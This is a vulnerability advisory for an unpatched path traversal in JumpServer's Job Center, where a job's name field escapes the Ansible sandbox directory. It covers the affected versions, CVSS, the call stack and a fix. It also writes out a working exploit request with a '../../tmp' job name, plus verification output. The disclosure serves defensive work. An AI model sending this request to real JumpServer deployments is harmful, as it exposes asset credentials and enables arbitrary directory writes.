# JumpServer — Job Center `Job.name` Path Traversal (Default-Role User Escapes the Ansible Sandbox Directory)

## Summary

| Field | Value |
|-------|-------|
| Product | JumpServer (open-source Privileged Access Management / bastion host) |
| Vendor repository | https://github.com/jumpserver/jumpserver |
| Vulnerability type | CWE-22 (Path Traversal) |
| Component | `apps/ops/models/job.py` (`JobExecution.private_dir`) |
| Affected versions | v3.0.0 (introduced 2022-11-11, commit `0044f112`) through **v4.10.16** (latest) |
| Fixed version | Not fixed as of v4.10.16 |
| Privileges required | Low — any account with the built-in `User` role (which holds `ops.job.*`) |
| Verification | Dynamically verified on `jumpserver/jms_all:v4.10.16`: a plain `User`-role account (`is_superuser=False`) created a job named `../../../../../../../tmp/jms_v006_<ts>`; the runner created that directory under `/tmp`, outside `ANSIBLE_DIR`. |

## Vulnerability Description

When a Job Center job runs, `JobExecution.private_dir` builds the per-execution working directory as `os.path.join(ANSIBLE_DIR, self.current_job.name, uniq)` with no path-traversal sanitization of the user-supplied `name`. A `name` containing `../` sequences escapes `ANSIBLE_DIR`; the runner then `os.makedirs()` the escaped path and writes the run's **inventory file** there — which in production contains the target assets' connection credentials (usernames, passwords, private keys). The built-in `User` role already grants `("ops","job","*","*")`, so no elevated permission is required to reach this sink.

## Impact

Any authenticated default-role user (on a deployment with command execution enabled) can cause credential-bearing inventory files to be written to an arbitrary attacker-chosen writable path outside the intended sandbox, and can create/remove arbitrary directories there — an integrity/availability primitive plus disclosure of asset connection secrets to a controlled location.

## GitHub Address

https://github.com/jumpserver/jumpserver

## Affected Version Range

v3.0.0 – v4.10.16 (latest). The unsanitized `private_dir` join has been present since introduction.

## CVSS 3.1

**Base score: 8.1 (High)**
`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`

Rationale: network-reachable, low complexity, only the default `User` role required (`PR:L`), no interaction; arbitrary-path write/delete of credential-bearing files affects confidentiality, integrity, and availability.

## Exploitation Conditions

- Any authenticated account with the default `User` role.
- `SECURITY_COMMAND_EXECUTION` is enabled (default off, but commonly enabled in production to use the batch job/command-execution feature). Without it, `POST /api/v1/ops/jobs/` for adhoc/playbook jobs is rejected.

## Exploitation Steps

1. Authenticate as any default-role user (web session or AccessKey).
2. `POST /api/v1/ops/jobs/` with body `{"name":"../../../../../../../tmp/jms_poc","type":"adhoc","module":"shell","args":"id","assets":[],"nodes":[],"is_periodic":false,"run_after_save":true}`.
3. The `name` is preserved and the job executes; the run directory (and its `inventory/hosts` file, which contains asset credentials in a real run with assets) is created under `/tmp/jms_poc...`, outside `ANSIBLE_DIR`.

## SINK

`apps/ops/models/job.py` — `private_dir` joins the unsanitized `name`:
```python
@property
def private_dir(self):
    uniq = ...
    return os.path.join(settings.ANSIBLE_DIR, self.current_job.name, uniq)   # name unsanitized -> ../ escapes
```

## SOURCE

The HTTP request body `name` (user-controlled, no path-traversal character validation) — `POST /api/v1/ops/jobs/` handled by `JobViewSet.perform_create` / `JobSerializer` (`apps/ops/serializers/job.py`), where `name` is a plain `CharField` without traversal checks.

## Call Stack

```
POST /api/v1/ops/jobs/  {"name": "../../../../tmp/jms_poc", ...}
  └─ JobViewSet.perform_create()                    apps/ops/api/job.py
       └─ run_job() → JobExecution created → execution.start()
            └─ get_runner() → JobExecution.private_dir            apps/ops/models/job.py  (os.path.join with traversal)
                 └─ os.makedirs(private_dir) ; inventory.write_to_file()   (writes outside ANSIBLE_DIR)
```

## Dynamic Verification (real instance)

Official `jumpserver/jms_all:v4.10.16`, `SECURITY_COMMAND_EXECUTION` enabled. Attacker = `lowpriv` (default `User` role, `is_superuser=False`), authenticated via AccessKey:

```
[*] acting as: lowpriv is_superuser=False
[*] POST /api/v1/ops/jobs/ name='../../../../../../../tmp/jms_v006_1785345879' -> 201 {"task_id":"623572e5-..."}
# on the host/container:
drwxr-xr-x 2 root root 4096 Jul 30 01:24 /tmp/jms_v006_1785345879     <-- created outside ANSIBLE_DIR
```

## PoC

`poc_03_job_name_path_traversal.py` (standalone; AccessKey auth). After running, verify `/tmp/jms_v006_*` exists on the JumpServer host.

## Suggested Fix

1. Sanitize/validate `Job.name` (and any value used to build filesystem paths): reject `/`, `\`, and `..`, or slugify it.
2. In `private_dir`, never interpolate user input into the path; derive the run directory solely from the server-generated execution UUID under `ANSIBLE_DIR`, and assert the resolved path stays within `ANSIBLE_DIR` (`os.path.realpath(...).startswith(ANSIBLE_DIR)`).
